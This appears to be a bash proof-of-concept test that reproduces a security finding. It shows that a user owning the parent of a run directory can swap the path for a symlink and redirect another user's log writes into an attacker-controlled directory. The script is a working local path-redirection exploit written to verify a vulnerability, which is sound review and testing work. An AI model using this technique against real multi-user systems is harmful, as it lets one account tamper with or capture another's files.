#!/usr/bin/env bash
set -Eeuo pipefail
umask 077
HELPER=${1:?path to exact extracted candidate helper}
source "$HELPER"
command -v setpriv >/dev/null

tmp=$(mktemp -d)
chmod 0755 "$tmp"
cleanup() { rm -rf -- "$tmp"; }
trap cleanup EXIT
parent="$tmp/attacker-owned-parent"
base="$parent/var"
outside="$parent/attacker-outside"
mkdir -m 0755 "$parent"
chown 1001:1001 "$parent"
mkdir -m 0700 "$base"
chown 1000:1000 "$base"

run_dir=$(setpriv --reuid=1000 --regid=1000 --clear-groups bash -c 'source "$1"; prepare_run_dir "$2"' _ "$HELPER" "$base")
run_name=${run_dir##*/}
printf 'ATTACK_PRECONDITION parent_owner=%s parent_mode=%s base_owner=%s base_mode=%s run_dir=%s\n' \
  "$(stat -c %u "$parent")" "$(stat -c %a "$parent")" \
  "$(stat -c %u "$base")" "$(stat -c %a "$base")" "$run_dir"

setpriv --reuid=1001 --regid=1001 --clear-groups bash -c \
  'chmod 0777 "$1"; mv "$2" "$2.saved"; mkdir -m 0777 "$3"; mkdir -m 0777 "$3/$4"; ln -s "$3" "$2"' \
  _ "$parent" "$base" "$outside" "$run_name"

setpriv --reuid=1000 --regid=1000 --clear-groups bash -c \
  'printf "cross-uid-redirection\\n" > "$1/attacker.log"' _ "$run_dir"
[[ "$(cat "$outside/$run_name/attacker.log")" == "cross-uid-redirection" ]]
echo 'FINDING_REPRODUCED_UNTRUSTED_PARENT_OWNER_CAN_REPLACE_RUN_PATH'
